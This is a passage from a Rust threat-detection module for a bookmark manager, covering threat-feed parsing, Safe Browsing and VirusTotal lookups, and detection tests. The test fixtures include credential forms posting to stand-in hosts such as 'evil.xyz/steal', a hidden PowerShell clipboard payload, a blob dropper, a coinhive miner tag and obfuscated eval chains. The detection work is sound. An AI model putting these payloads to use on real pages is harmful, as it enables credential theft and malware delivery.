    let mut hosts = HashSet::new();
    for line in feed_lines(text) {
        let Some((_, key)) = netcore::normalized_url_key(line) else {
            continue;
        };
        if let Ok(parsed) = Url::parse(line) {
            if let Some(host) = netcore::normalized_host(&parsed) {
                // 仅原始公网 IP 宿主具备「整站恶意」语义
                if host.parse::<std::net::IpAddr>().is_ok() {
                    hosts.insert(host);
                }
            }
        }
        urls.insert(key);
    }
    (urls, hosts)
}

fn parse_host_feed(text: &str) -> HashSet<String> {
    let mut hosts = HashSet::new();
    for line in feed_lines(text) {
        let mut entry = line;
        if let Some(rest) = entry.strip_prefix("||") {
            entry = rest;
        }
        let entry = entry.trim_end_matches('^').trim();
        let host = if entry.contains("://") {
            host_of(entry)
        } else {
            entry.split('/').next().unwrap_or(entry).to_string()
        };
        let host = host
            .split(':')
            .next()
            .unwrap_or("")
            .trim()
            .trim_start_matches("*.")
            .trim_end_matches('.')
            .to_ascii_lowercase();
        // 统一去除 www. 前缀：否则 `www.evil.xyz` 永远命中不了 `evil.xyz` 书签
        let host = host_key(&host).to_string();
        if !host.is_empty() && host.contains('.') {
            hosts.insert(host);
        }
    }
    hosts
}

fn feed_signal(final_url: &str, original_url: &str, feeds: &ThreatFeedSnapshot) -> Option<ThreatSignal> {
    let host = host_of(final_url);
    let host = if host.is_empty() {
        host_of(original_url)
    } else {
        host
    };
    let host = host_key(&host).to_string();
    let keys: Vec<String> = [final_url, original_url]
        .iter()
        .filter_map(|raw| netcore::normalized_url_key(raw).map(|(_, key)| key))
        .collect();
    // 精确 URL：来源各自归因，绝不再靠「是否同时命中主机」猜来源
    if keys.iter().any(|key| feeds.openphish_urls.contains(key)) {
        return Some(ThreatSignal::new(
            "INTEL_OPENPHISH_URL",
            "intel",
            "critical",
            90,
            "命中 OpenPhish 钓鱼情报库",
        ));
    }
    if keys.iter().any(|key| feeds.urlhaus_hit(key)) {
        return Some(ThreatSignal::new(
            "INTEL_URLHAUS_URL",
            "intel",
            "critical",
            90,
            "命中 URLhaus 恶意 URL 情报库",
        ));
    }
    if feeds.malware_hosts.contains(&host) {
        return Some(ThreatSignal::new(
            "INTEL_URLHAUS_HOST",
            "intel",
            "critical",
            90,
            "命中 URLhaus 恶意主机情报库",
        ));
    }
    if host_suffix_hit(&host, &feeds.phishing_hosts) {
        return Some(ThreatSignal::new(
            "INTEL_PHISHING_HOST",
            "intel",
            "critical",
            90,
            "命中 Phishing Army 钓鱼域名情报库",
        ));
    }
    None
}

fn host_suffix_hit(host: &str, hosts: &HashSet<String>) -> bool {
    let mut current = host;
    loop {
        if hosts.contains(current) {
            return true;
        }
        match current.split_once('.') {
            Some((_, rest)) if rest.contains('.') => current = rest,
            _ => return false,
        }
    }
}

// ---------------------------------------------------------------------------
// Layer 3：可选云端威胁情报
// ---------------------------------------------------------------------------

pub async fn check_cloud_intel(
    client: &reqwest::Client,
    url: &str,
    safe_browsing_key: &str,
    virus_total_key: &str,
) -> Vec<ThreatSignal> {
    let mut signals = Vec::new();
    if !safe_browsing_key.trim().is_empty() {
        if let Some(signal) = check_safe_browsing(client, url, safe_browsing_key.trim()).await {
            signals.push(signal);
        }
    }
    if !virus_total_key.trim().is_empty() {
        if let Some(signal) = check_virus_total(client, url, virus_total_key.trim()).await {
            signals.push(signal);
        }
    }
    signals
}

async fn check_safe_browsing(
    client: &reqwest::Client,
    url: &str,
    key: &str,
) -> Option<ThreatSignal> {
    let body = json!({
        "client": {
            "clientId": "bookmark-manager",
            "clientVersion": env!("CARGO_PKG_VERSION")
        },
        "threatInfo": {
            "threatTypes": [
                "MALWARE",
                "SOCIAL_ENGINEERING",
                "UNWANTED_SOFTWARE",
                "POTENTIALLY_HARMFUL_APPLICATION"
            ],
            "platformTypes": ["ANY_PLATFORM"],
            "threatEntryTypes": ["URL"],
            "threatEntries": [{ "url": url }]
        }
    });
    let mut endpoint =
        Url::parse("https://safebrowsing.googleapis.com/v4/threatMatches:find").ok()?;
    endpoint.query_pairs_mut().append_pair("key", key);
    let response = client
        .post(endpoint)
        .timeout(Duration::from_secs(CLOUD_TIMEOUT_SECS))
        .json(&body)
        .send()
        .await
        .ok()?;
    if !response.status().is_success() {
        return None;
    }
    let value: Value = response.json().await.ok()?;
    let matches = value.get("matches").and_then(Value::as_array)?;
    if matches.is_empty() {
        return None;
    }
    let threat = matches
        .iter()
        .filter_map(|item| item.get("threatType").and_then(Value::as_str))
        .next()
        .unwrap_or("MALWARE");
    let (label, _category) = match threat {
        "SOCIAL_ENGINEERING" => ("社交工程钓鱼", "phishing"),
        "UNWANTED_SOFTWARE" | "POTENTIALLY_HARMFUL_APPLICATION" => ("潜在有害程序", "malware"),
        _ => ("恶意软件", "malware"),
    };
    Some(ThreatSignal::new(
        "CLOUD_SAFE_BROWSING",
        "intel",
        "critical",
        95,
        format!("Google Safe Browsing 标记为{label}"),
    ))
}

async fn check_virus_total(
    client: &reqwest::Client,
    url: &str,
    key: &str,
) -> Option<ThreatSignal> {
    let id = base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(url.as_bytes());
    let response = client
        .get(format!("https://www.virustotal.com/api/v3/urls/{id}"))
        .header("x-apikey", key)
        .timeout(Duration::from_secs(CLOUD_TIMEOUT_SECS))
        .send()
        .await
        .ok()?;
    if !response.status().is_success() {
        return None;
    }
    let value: Value = response.json().await.ok()?;
    let stats = value
        .get("data")
        .and_then(|data| data.get("attributes"))
        .and_then(|attributes| attributes.get("last_analysis_stats"))?;
    let malicious = stats.get("malicious").and_then(Value::as_i64).unwrap_or(0);
    let suspicious = stats
        .get("suspicious")
        .and_then(Value::as_i64)
        .unwrap_or(0);
    if malicious >= 2 {
        return Some(ThreatSignal::new(
            "CLOUD_VIRUSTOTAL",
            "intel",
            "critical",
            95,
            format!("VirusTotal {malicious} 家引擎判定为恶意"),
        ));
    }
    if malicious == 1 || suspicious >= 2 {
        return Some(ThreatSignal::new(
            "CLOUD_VIRUSTOTAL",
            "intel",
            "high",
            55,
            format!("VirusTotal 可疑（恶意 {malicious} · 可疑 {suspicious}）"),
        ));
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(
        url: &str,
        html: &str,
        remote_title: &str,
        whois: &Value,
        feeds: Option<&ThreatFeedSnapshot>,
        trusted_domains: &[String],
    ) -> Value {
        let headers = json!({});
        analyze_site(&AnalyzeInput {
            original_url: url,
            final_url: url,
            status_code: 200,
            status_message: "ok",
            redirected: false,
            domain_changed: false,
            content_type: "text/html",
            headers: &headers,
            html,
            remote_title,
            site_name: "",
            whois,
            feeds,
            trusted_domains,
        })
    }

    fn analyze(url: &str, html: &str) -> Value {
        run(url, html, "", &json!({}), None, &[])
    }

    fn codes(report: &Value) -> Vec<String> {
        report
            .get("signals")
            .and_then(Value::as_array)
            .map(|items| {
                items
                    .iter()
                    .filter_map(|item| item.get("code").and_then(Value::as_str))
                    .map(str::to_string)
                    .collect()
            })
            .unwrap_or_default()
    }

    #[test]
    fn punycode_homograph_with_brand_login_is_dangerous() {
        let report = run(
            "https://xn--pypal-4ve.com/login",
            "<input type=\"password\">",
            "PayPal Login",
            &json!({}),
            None,
            &[],
        );
        assert_eq!(report["level"], json!("danger"));
        assert!(codes(&report).contains(&"PUNYCODE_HOMOGRAPH".to_string()));
        assert!(codes(&report).contains(&"BRAND_IMPERSONATION_FORM".to_string()));
    }

    #[test]
    fn userinfo_obfuscation_is_critical() {
        let report = analyze("https://paypal.com@evil.xyz/", "");
        assert_eq!(report["level"], json!("danger"));
        assert!(codes(&report).contains(&"URL_USERINFO_OBFUSCATION".to_string()));
    }

    #[test]
    fn brand_subdomain_and_typosquatting_are_dangerous() {
        let spoof = analyze(
            "https://apple-id.verify.xyz/login",
            "<input type='password'>",
        );
        assert_eq!(spoof["level"], json!("danger"));
        assert!(codes(&spoof).contains(&"BRAND_SUBDOMAIN_SPOOF".to_string()));

        // 短品牌词（JD）按片段匹配，不能被长度过滤漏掉
        let jd = analyze("https://jd-login.verify.xyz/", "");
        assert!(codes(&jd).contains(&"BRAND_SUBDOMAIN_SPOOF".to_string()));

        let typo = analyze("https://paypa1.com/login", "<input type='password'>");
        assert_eq!(typo["level"], json!("danger"));
        assert!(codes(&typo).contains(&"BRAND_TYPOSQUATTING".to_string()));
    }

    #[test]
    fn official_and_clean_sites_stay_safe() {
        for (url, html) in [
            ("https://github.com/login", "<input type='password'>"),
            ("https://www.apple.com", ""),
            ("https://klingai.com", ""),
            ("https://my-clean-blog.xyz/post", "<p>hello</p>"),
        ] {
            let report = analyze(url, html);
            assert_eq!(report["level"], json!("safe"), "{url}: {report}");
            assert!(codes(&report).is_empty(), "{url}: {report}");
        }
    }

    #[test]
    fn private_and_localhost_pages_are_exempt_from_ip_and_http_alerts() {
        for url in ["http://192.168.1.1/login", "http://localhost:8080/login"] {
            let report = analyze(url, "<input type='password'>");
            assert_eq!(report["level"], json!("safe"), "{url}: {report}");
            assert!(!codes(&report).contains(&"HTTP_CLEARTEXT_PASSWORD".to_string()));
            assert!(!codes(&report).contains(&"IP_HOST_LOGIN_FORM".to_string()));
        }
    }

    #[test]
    fn local_host_covers_internal_names_and_single_label() {
        // 云端上报门控：这些主机绝不能把地址发给 Google / VirusTotal
        for host in [
            "localhost",
            "nas.local",
            "printer.lan",
            "router.internal",
            "pi.home.arpa",
            "dev.localhost",
            "nas",
            "127.0.0.1",
            "192.168.1.10",
            "::1",
            "[fe80::1]",
        ] {
            assert!(is_local_host(host), "{host} 必须视为本地/内网");
        }
        for host in ["example.com", "www.google.com", "8.8.8.8", "2001:4860:4860::8888"] {
            assert!(!is_local_host(host), "{host} 属公网，不得拦截上报");
        }
    }

    #[test]
    fn cross_origin_password_form_is_critical() {
        let report = analyze(
            "https://shop.example.com/login",
            "<form action=\"https://evil-collect.xyz/steal\"><input type='password'></form>",
        );
        assert_eq!(report["level"], json!("danger"));
        assert!(codes(&report).contains(&"CROSS_ORIGIN_CRED_FORM".to_string()));
    }

    #[test]
    fn cleartext_http_password_is_flagged_but_only_caution() {
        let report = analyze("http://public-shop.com/login", "<input type='password'>");
        assert_eq!(report["level"], json!("caution"));
        assert!(codes(&report).contains(&"HTTP_CLEARTEXT_PASSWORD".to_string()));
    }

    #[test]
    fn executable_payload_and_official_distribution() {
        let risky = analyze("https://evil.example.com/download/setup.exe", "");
        assert!(codes(&risky).contains(&"DANGEROUS_PAYLOAD_DOWNLOAD".to_string()));
        assert_eq!(risky["level"], json!("caution"));

        let official = analyze(
            "https://github.com/foo/bar/releases/download/setup.exe",
            "",
        );
        assert_eq!(official["level"], json!("safe"));
        let signal = official["signals"]
            .as_array()
            .and_then(|items| items.first())
            .unwrap();
        assert_eq!(signal["severity"], json!("low"));
    }

    #[test]
    fn meta_refresh_to_executable_is_critical() {
        let report = analyze(
            "https://evil.example.com/",
            "<meta http-equiv=\"refresh\" content=\"0;url=/setup.exe\">",
        );
        assert_eq!(report["level"], json!("danger"));
        assert!(codes(&report).contains(&"META_REFRESH_EXECUTABLE".to_string()));
    }

    #[test]
    fn hidden_cross_origin_iframe_is_flagged() {
        let report = analyze(
            "https://shop.example.com/",
            "<iframe src=\"https://ads.other.xyz/x\" width=\"0\" height=\"0\"></iframe>",
        );
        assert_eq!(report["level"], json!("caution"));
        assert!(codes(&report).contains(&"HIDDEN_CROSS_ORIGIN_IFRAME".to_string()));
    }

    #[test]
    fn blob_dropper_miner_clickfix_and_eval_are_detected() {
        // 载荷行为检测只在真实 <script> 块内生效（正文文字不构成投毒）
        let blob = analyze(
            "https://evil.example.com/",
            "<script>const u=URL.createObjectURL(blob); a.download='dropper.exe'</script>",
        );
        assert!(codes(&blob).contains(&"BLOB_EXECUTABLE_DROPPER".to_string()), "{blob}");

        let miner = analyze(
            "https://evil.example.com/",
            "<script src=\"https://coinhive.com/lib/coinhive.min.js\"></script>",
        );
        assert!(codes(&miner).contains(&"CRYPTO_MINER_SIGNATURE".to_string()));

        let clickfix = analyze(
            "https://evil.example.com/",
            "<script>navigator.clipboard.writeText('powershell -w hidden -enc AAA')</script>",
        );
        assert!(codes(&clickfix).contains(&"SCAREWARE_OR_CLICKFIX".to_string()), "{clickfix}");

        let eval = analyze("https://evil.example.com/", "eval(atob('ZXZhbA=='))");
        assert!(codes(&eval).contains(&"OBFUSCATED_EVAL_CHAIN".to_string()));
    }

    #[test]
    fn local_feed_url_and_domain_hits_are_dangerous() {
        let url = "https://bad.example.com/payload.bin";
        let mut snapshot = ThreatFeedSnapshot {
            updated_at: kv::now_millis(),
            ..Default::default()
        };
        snapshot
            .urlhaus_urls
            .insert(netcore::normalized_url_key(url).unwrap().1);
        snapshot.malware_hosts.insert("bad.example.com".to_string());
        let report = run(url, "", "", &json!({}), Some(&snapshot), &[]);
        assert_eq!(report["level"], json!("danger"));
        assert!(codes(&report).contains(&"INTEL_URLHAUS_URL".to_string()));
        assert!(report["summary"].as_str().unwrap().contains("URLhaus"));

        let mut domains = ThreatFeedSnapshot {
            updated_at: kv::now_millis(),
            ..Default::default()
        };
        domains.phishing_hosts.insert("evil.example".to_string());
        let report = run(
            "https://login.evil.example/account",
            "",
            "",
            &json!({}),
            Some(&domains),
            &[],
        );
        assert_eq!(report["level"], json!("danger"));
        assert!(codes(&report).contains(&"INTEL_PHISHING_HOST".to_string()));
        assert!(report["summary"].as_str().unwrap().contains("疑似钓鱼网站"));
    }

    #[test]
    fn trusted_domains_keep_original_signals() {
        let mut snapshot = ThreatFeedSnapshot {
            updated_at: kv::now_millis(),
            ..Default::default()
        };
        snapshot.phishing_hosts.insert("evil.example".to_string());
        let trusted = vec!["evil.example".to_string()];
        let report = run(
            "https://login.evil.example/",
            "",
            "",
            &json!({}),
            Some(&snapshot),
            &trusted,
        );
        assert_eq!(report["trusted"], json!(true));
        assert_eq!(report["level"], json!("danger"));
        assert!(!codes(&report).is_empty());
    }

    #[test]
    fn store_loads_local_snapshot_without_network() {
        let dir = std::env::temp_dir().join(format!(
            "bm-threat-feed-{}-{}",
            std::process::id(),
            kv::now_millis()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let snapshot = ThreatFeedSnapshot {
            urlhaus_urls: HashSet::from(["https://bad.example/x".to_string()]),
            malware_hosts: HashSet::from(["203.0.113.9".to_string()]),
            phishing_hosts: HashSet::from(["phish.example".to_string()]),
            updated_at: kv::now_millis(),
            sources: vec![FeedSourceStatus {
                name: "URLhaus".to_string(),
                count: 1,
                updated_at: kv::now_millis(),
                error: None,
            }],
            ..Default::default()
        };
        std::fs::write(
            dir.join("snapshot.json"),
            serde_json::to_vec(&snapshot).unwrap(),
        )
        .unwrap();
        let store = ThreatFeedStore::load(dir.clone());
        let status = store.status();
        assert_eq!(status["totalUrls"], json!(1));
        assert_eq!(status["malwareHosts"], json!(1));
        assert_eq!(status["phishingHosts"], json!(1));
        assert_eq!(status["refreshing"], json!(false));
        assert!(!store.needs_refresh());
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn dead_pages_still_use_url_structure_and_local_intel() {
        let url = "https://paypal.com@evil.xyz/login";
        let headers = json!({});
        let whois = json!({});
        let mut feeds = ThreatFeedSnapshot {
            updated_at: kv::now_millis(),
            ..Default::default()
        };
        feeds.openphish_urls.insert(
            netcore::normalized_url_key(url)
                .unwrap()
                .1,
        );
        let report = analyze_site(&AnalyzeInput {
            original_url: url,
            final_url: url,
            status_code: 0,
            status_message: "连接超时",
            redirected: false,
            domain_changed: false,
            content_type: "",
            headers: &headers,
            html: "",
            remote_title: "",
            site_name: "",
            whois: &whois,
            feeds: Some(&feeds),
            trusted_domains: &[],
        });
        assert_eq!(report["level"], json!("danger"));
        assert_eq!(report["analyzed"], json!(false));
        let codes = codes(&report);
        assert!(codes.contains(&"URL_USERINFO_OBFUSCATION".to_string()));
        assert!(codes.contains(&"INTEL_OPENPHISH_URL".to_string()));

        // 完全无法抓取且无任何信号 → unknown，而不是 safe
        let report = analyze_site(&AnalyzeInput {
            original_url: "https://healthy-looking.example/",
            final_url: "https://healthy-looking.example/",
            status_code: 0,
            status_message: "连接超时",
            redirected: false,
            domain_changed: false,
            content_type: "",
            headers: &headers,
            html: "",
            remote_title: "",
            site_name: "",
            whois: &whois,
            feeds: None,
            trusted_domains: &[],
        });
        assert_eq!(report["level"], json!("unknown"));
    }

    #[test]
    fn feed_parsers_normalize_urls_and_domains() {
        let (urls, hosts) = parse_url_feed(
            "# comment\nhttps://Bad.Example/path?x=1\nnot-a-url\nhttps://bad.example/path?x=1\n\
             http://203.0.113.9/dropper.exe\n",
        );
        // 域名绝不进入主机黑名单，只有原始公网 IP 才有「整站恶意」语义
        assert!(!hosts.contains("bad.example"));
        assert!(hosts.contains("203.0.113.9"));
        assert_eq!(urls.len(), 2);
        assert!(urls.contains(&netcore::normalized_url_key("https://bad.example/path?x=1").unwrap().1));

        let hosts = parse_host_feed(
            "||evil.example^\n# c\nhttp://phish.example/x\nplain.example:8080\n||WWW.Phish2.example^\n",
        );
        assert!(hosts.contains("evil.example"));
        assert!(hosts.contains("phish.example"));
        assert!(hosts.contains("plain.example"));
        // www. 前缀必须剥离，否则钓鱼域名永远命中不了裸域书签
        assert!(hosts.contains("phish2.example"));
    }

    // ---- 防误报回归：真实高频正规站点必须保持 safe ----

    #[test]
    fn popular_legit_sites_are_never_flagged() {
        let cases: &[(&str, &str)] = &[
            // 短域名 / 编辑距离相近的独立品牌
            ("https://gitlab.com/explore", ""),
            ("https://vite.dev/guide/", ""),
            ("https://www.youku.com/", ""),
            ("https://www.mail.com/", ""),
            ("https://www.hsbc.com/", ""),
            ("https://github.com/torvalds/linux", ""),
            ("https://www.amazon.co.jp/", ""),
            ("https://www.icloud.com.cn/", ""),
            ("https://portal.azure.com/", ""),
            ("https://www.alibabacloud.com/", ""),
            ("https://google.github.io/styleguide/", ""),
            ("https://ru.wikipedia.org/wiki/Москва", ""),
            ("https://www.line.me/", ""),
            ("https://www.time.com/", ""),
            ("https://wise.com/", ""),
            ("https://www.nike.com/", ""),
            ("https://baike.com/", ""),
            ("https://openapi.org/", ""),
        ];
        for (url, html) in cases {
            let report = analyze(url, html);
            assert_eq!(report["level"], json!("safe"), "{url} → {report}");
            assert!(codes(&report).is_empty(), "{url} → {report}");
        }
    }

    #[test]
    fn gtm_noscript_iframe_is_not_hidden_cross_origin() {
        let html = "<noscript><iframe src=\"https://www.googletagmanager.com/ns.html?id=GTM-XYZ\" \
                    height=\"0\" width=\"0\" style=\"display:none;visibility:hidden\"></iframe></noscript>";
        let report = analyze("https://shop.example.com/", html);
        assert!(!codes(&report).contains(&"HIDDEN_CROSS_ORIGIN_IFRAME".to_string()), "{report}");
        assert_eq!(report["level"], json!("safe"), "{report}");
    }

    #[test]
    fn border_width_zero_iframe_is_not_hidden() {
        // `border-width:0` 不能因为包含 `width:0` 就被当作隐藏 iframe
        let html = "<iframe src=\"https://ads.other.xyz/x\" style=\"border-width:0\"></iframe>";
        let report = analyze("https://shop.example.com/", html);
        assert!(!codes(&report).contains(&"HIDDEN_CROSS_ORIGIN_IFRAME".to_string()), "{report}");
    }

    #[test]
    fn tech_article_with_copy_powershell_and_curl_pipe_is_safe() {
        let html = "<h1>如何安装</h1><pre id=\"cmd\">curl -fsSL https://get.example.sh | sh</pre>\
                    <button onclick=\"navigator.clipboard.writeText(document.getElementById('cmd').textContent)\">复制安装命令</button>\
                    <pre>powershell -Command Install-Module Foo</pre>\
                    <p>私钥与助记词请勿泄露，妥善保存你的 seed phrase。</p>";
        let report = analyze("https://docs.example.com/install", html);
        assert_eq!(report["level"], json!("safe"), "{report}");
        assert!(codes(&report).is_empty(), "{report}");
    }

    #[test]
    fn paragraph_text_with_sensitive_words_is_not_a_sensitive_form() {
        // 正文里出现 cvv / 银行卡 / 私钥 不算表单收集
        let html = "<article><p>CVV 是银行卡背面的三位安全码，私钥与助记词切勿外泄。</p></article>";
        let report = analyze("https://blog.example.com/post", html);
        assert!(!codes(&report).contains(&"BRAND_IMPERSONATION_FORM".to_string()));
        assert_eq!(report["level"], json!("safe"), "{report}");
    }

    #[test]
    fn cvv_requires_word_boundary_inside_form() {
        // `name="cvvery"` 不是 CVV 输入框
        let html = "<form action=\"/x\"><input name=\"cvvery\" placeholder=\"type here\"></form>";
        let report = analyze("https://shop.example.com/", html);
        assert!(!codes(&report).contains(&"CROSS_ORIGIN_CRED_FORM".to_string()));
        // 真正的 CVV 字段仍应被识别为敏感输入
        let real = "<form action=\"https://evil.xyz/steal\"><input name=\"cvv\" maxlength=\"4\"></form>";
        let report = analyze("https://shop.example.com/", real);
        assert!(codes(&report).contains(&"CROSS_ORIGIN_CRED_FORM".to_string()), "{report}");
    }

    #[test]
    fn urlhaus_host_poisoning_no_longer_flags_shared_platforms() {
        // URLhaus 里托管在 github.com 的一条恶意文件，不能让整个 github.com 标红
        let (_, hosts) = parse_url_feed("https://github.com/evil/repo/raw/master/payload.exe\n");
        assert!(hosts.is_empty(), "共享托管域名绝不能进入主机黑名单: {hosts:?}");

        // 精确 URL 命中仍然要检出
        let url = "https://github.com/evil/repo/raw/master/payload.exe";
        let mut snapshot = ThreatFeedSnapshot {
            updated_at: kv::now_millis(),
            ..Default::default()
        };
        snapshot
            .urlhaus_urls
            .insert(netcore::normalized_url_key(url).unwrap().1);
        let report = run(url, "", "", &json!({}), Some(&snapshot), &[]);
        assert_eq!(report["level"], json!("danger"));
        assert!(codes(&report).contains(&"INTEL_URLHAUS_URL".to_string()));

        // 同一平台上的其他正常页面不受影响
        let clean = run(
            "https://github.com/torvalds/linux",
            "",
            "",
            &json!({}),
            Some(&snapshot),
            &[],
        );
        assert_eq!(clean["level"], json!("safe"), "{clean}");
    }

    #[test]
    fn boolean_hidden_iframe_is_flagged() {
        // 独立布尔 `hidden` 属性同样构成隐藏 iframe
        let report = analyze(
            "https://shop.example.com/",
            "<iframe src=\"https://ads.other.xyz/x\" hidden></iframe>",
        );
        assert!(
            codes(&report).contains(&"HIDDEN_CROSS_ORIGIN_IFRAME".to_string()),
            "{report}"
        );
    }

    #[test]
    fn protocol_relative_hidden_iframe_is_flagged() {
        // 协议相对 `//evil.xyz` 不能绕过隐藏跨域检测
        let report = analyze(
            "https://shop.example.com/",
            "<iframe src=\"//ads.other.xyz/x\" width=\"0\" height=\"0\"></iframe>",
        );
        assert!(
            codes(&report).contains(&"HIDDEN_CROSS_ORIGIN_IFRAME".to_string()),
            "{report}"
        );
    }

    #[test]
    fn russian_wikipedia_path_is_not_homograph() {
        let report = analyze("https://ru.wikipedia.org/wiki/Москва", "");
        assert!(!codes(&report).contains(&"PUNYCODE_HOMOGRAPH".to_string()));
    }

    #[test]
    fn ipv6_loopback_is_treated_as_local() {
        let report = analyze("http://[::1]:8080/login", "<input type='password'>");
        assert_eq!(report["level"], json!("safe"), "{report}");
        assert!(!codes(&report).contains(&"IP_HOST_LOGIN_FORM".to_string()));
    }

    #[test]
    fn public_ipv6_login_form_is_still_detected() {
        // 方括号剥离后公网 IPv6 必须仍能命中 IP 直连登录表单，不能被静默放过
        let report = analyze("http://[2001:4860:4860::8888]/login", "<input type='password'>");
        assert!(
            codes(&report).contains(&"IP_HOST_LOGIN_FORM".to_string()),
            "公网 IPv6 漏检: {report}"
        );
        // IP 直连 + 明文 HTTP + 密码框叠加，应判 danger
        assert_eq!(report["level"], json!("danger"), "{report}");
    }

    // ---- 真实威胁与绕过防护 ----

    #[test]
    fn unquoted_cross_origin_form_action_is_detected() {
        let report = analyze(
            "https://shop.example.com/login",
            "<form action=https://evil.xyz/steal><input type=password></form>",
        );
        assert_eq!(report["level"], json!("danger"), "{report}");
        assert!(codes(&report).contains(&"CROSS_ORIGIN_CRED_FORM".to_string()));
    }

    #[test]
    fn protocol_relative_cross_origin_form_is_detected() {
        let report = analyze(
            "https://shop.example.com/login",
            "<form action=//evil.xyz/steal><input type='password'></form>",
        );
        assert!(codes(&report).contains(&"CROSS_ORIGIN_CRED_FORM".to_string()), "{report}");
    }

    #[test]
    fn unquoted_meta_refresh_to_executable_is_detected() {
        let report = analyze(
            "https://evil.example.com/",
            "<meta http-equiv=refresh content=0;url=/setup.exe>",
        );
        assert!(codes(&report).contains(&"META_REFRESH_EXECUTABLE".to_string()), "{report}");
    }

    #[test]
    fn real_from_char_code_obfuscation_is_detected() {
        let payload: Vec<String> = (0..60).map(|i| (104 + i % 20).to_string()).collect();
        let html = format!("<script>var s=String.fromCharCode({});</script>", payload.join(", "));
        let report = analyze("https://evil.example.com/", &html);
        assert!(codes(&report).contains(&"OBFUSCATED_EVAL_CHAIN".to_string()), "{report}");

        // 单个数字参数不是混淆
        let single = analyze("https://example.com/", "<script>String.fromCharCode(65)</script>");
        assert!(!codes(&single).contains(&"OBFUSCATED_EVAL_CHAIN".to_string()));
    }

    #[test]
    fn real_clickfix_hidden_execution_is_detected() {
        let html = "<script>navigator.clipboard.writeText('powershell -w hidden -enc SQBFAFgA')</script>";
        let report = analyze("https://evil.example.com/", html);
        assert!(codes(&report).contains(&"SCAREWARE_OR_CLICKFIX".to_string()), "{report}");
    }

    #[test]
    fn blob_dropper_requires_script_assignment_and_real_extension() {
        // 正文里的 ".scroll" / ".screen" 不是下载载荷
        let benign = analyze(
            "https://example.com/",
            "<p>scroll with mouse; screen reader friendly</p><script>window.addEventListener('scroll',()=>{})</script>",
        );
        assert!(!codes(&benign).contains(&"BLOB_EXECUTABLE_DROPPER".to_string()), "{benign}");

        let malicious = analyze(
            "https://evil.example.com/",
            "<script>const a=document.createElement('a');a.download='dropper.exe';a.href=URL.createObjectURL(b)</script>",
        );
        assert!(codes(&malicious).contains(&"BLOB_EXECUTABLE_DROPPER".to_string()), "{malicious}");
    }

    #[test]
    fn typosquatting_gradient_matches_severity_rules() {
        // 形近替换精准碰撞 → critical
        let paypa1 = analyze("https://paypa1.com/login", "");
        let signal = paypa1["signals"]
            .as_array()
            .unwrap()
            .iter()
            .find(|item| item["code"] == json!("BRAND_TYPOSQUATTING"))
            .expect("应交由形近判定命中");
        assert_eq!(signal["severity"], json!("critical"));

        // 纯编辑距离且无敏感表单 → medium（不直接判 danger）
        let typo_only = analyze("https://palpal.com/", "");
        assert_eq!(typo_only["level"], json!("caution"), "{typo_only}");

        // 纯编辑距离 + 品牌标题声明 → 升格 critical
        let declared = run(
            "https://palpal.com/",
            "",
            "PayPal",
            &json!({}),
            None,
            &[],
        );
        let signal = declared["signals"]
            .as_array()
            .unwrap()
            .iter()
            .find(|item| item["code"] == json!("BRAND_TYPOSQUATTING"))
            .expect("形近域名应命中");
        assert_eq!(signal["severity"], json!("critical"), "{declared}");
        assert_eq!(declared["level"], json!("danger"), "{declared}");

        // 同主域不同 TLD 不算仿冒
        let regional = analyze("https://www.amazon.co.jp/", "");
        assert_eq!(regional["level"], json!("safe"), "{regional}");
    }

    #[test]
    fn trusted_domains_do_not_leak_to_shared_hosts() {
        let trusted = vec!["myblog.github.io".to_string()];
        let own = run(
            "https://myblog.github.io/post",
            "",
            "",
            &json!({}),
            None,
            &trusted,
        );
        assert_eq!(own["trusted"], json!(true));
        let other = run(
            "https://evil.github.io/post",
            "",
            "",
            &json!({}),
            None,
            &trusted,
        );
        assert_eq!(other["trusted"], json!(false));
    }

    #[test]
    fn privacy_switch_disables_analysis_and_cloud() {
        let settings = ThreatSettings::from_value(&json!({
            "enabled": false,
            "enableSafeBrowsing": true,
            "enableVirusTotal": true,
            "safeBrowsingKey": "k1",
            "virusTotalKey": "k2"
        }));
        assert!(!settings.analysis_enabled());
        assert!(!settings.cloud_ready(), "隐私总开关关闭时不得调用任何云查询");

        // 单项开关独立：只开 Safe Browsing 时不应把 VirusTotal Key 也发出去
        // （Key 由 AppState 解封注入，这里手动模拟注入结果）
        let mut partial = ThreatSettings::from_value(&json!({
            "enableSafeBrowsing": true,
            "enableVirusTotal": false
        }));
        partial.safe_browsing_key = "k1".to_string();
        partial.virus_total_key = "k2".to_string();
        assert!(partial.cloud_ready());
        assert!(partial.enable_safe_browsing);
        assert!(!partial.enable_virus_total);

        // 兼容旧版 cloudEnabled
        let legacy = ThreatSettings::from_value(&json!({ "cloudEnabled": true }));
        assert!(legacy.enable_safe_browsing);
        assert!(legacy.enable_virus_total);
    }

    #[test]
    fn virustotal_single_engine_high_falls_into_caution() {
        let report = finalize(
            vec![ThreatSignal::new(
                "CLOUD_VIRUSTOTAL",
                "intel",
                "high",
                55,
                "VirusTotal 可疑（恶意 1 · 可疑 2）",
            )],
            true,
            false,
            None,
        );
        assert_eq!(report["level"], json!("caution"), "{report}");
    }

    #[test]
    fn refresh_guard_resets_flag_on_drop_including_cancel() {
        // 单飞标记必须由 RAII 守卫复位：任务被取消 / panic 时也不能永锁
        let flag = Arc::new(AtomicBool::new(false));
        {
            let guard = OwnedRefreshGuard::acquire(&flag);
            assert!(guard.is_some(), "首次获取应成功");
            assert!(flag.load(Ordering::Acquire));
            // 并发第二次获取必须失败（单飞）
            assert!(OwnedRefreshGuard::acquire(&flag).is_none());
        }
        assert!(!flag.load(Ordering::Acquire), "守卫 drop 后必须复位");

        // 模拟 panic 展开路径：Drop 仍然复位
        let flag2 = Arc::new(AtomicBool::new(false));
        let panic_flag = flag2.clone();
        let result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(move || {
            let _guard = OwnedRefreshGuard::acquire(&panic_flag).expect("获取成功");
            panic!("模拟任务取消");
        }));
        assert!(result.is_err());
        assert!(!flag2.load(Ordering::Acquire), "panic 后标记仍须复位");
    }

    #[test]
    fn refresh_guard_survives_move_into_async_task() {
        // 回归：守卫必须能 move 进 spawn 的闭包并保持「占用」，
        // 否则 if 中就地 acquire 会立刻 Drop 复位，引发并发刷新风暴。
        let store = ThreatFeedStore::load(
            std::env::temp_dir().join(format!("bm-threat-guard-{}", std::process::id())),
        );
